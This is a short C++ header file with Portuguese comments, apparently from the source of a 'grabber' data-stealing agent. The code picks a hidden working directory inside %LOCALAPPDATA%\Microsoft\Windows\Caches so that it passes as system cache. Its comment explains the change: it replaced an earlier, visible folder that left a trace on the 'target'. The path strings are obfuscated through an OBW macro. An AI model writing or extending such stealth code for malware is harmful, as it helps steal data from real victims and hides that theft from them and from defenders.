// language: C++, file: paths.h
// Diretorio de trabalho do agente.
//
// Antes era C:\grabber_output: pasta com nome de familia no root do C:, o
// rastro mais visivel que o agente deixava no alvo. Agora fica dentro do
// %LOCALAPPDATA%\Microsoft\Windows\Caches, oculto, junto de cache de sistema
// (que e exatamente o que o nome diz ser).

#ifndef PATHS_H
#define PATHS_H

#include <string>

#include <windows.h>

#include "obfuscate.h"

inline std::wstring output_root() {
    wchar_t base[MAX_PATH] = {};
    if (GetEnvironmentVariableW(OBW(L"LOCALAPPDATA").c_str(), base, MAX_PATH) > 0) {
        return std::wstring(base) +
               OBW(L"\\Microsoft\\Windows\\Caches\\Local");
    }
    wchar_t temp[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp) > 0) {
        return std::wstring(temp) + OBW(L"Local");
    }
    return OBW(L"C:\\Windows\\Temp\\Local");
}

#endif
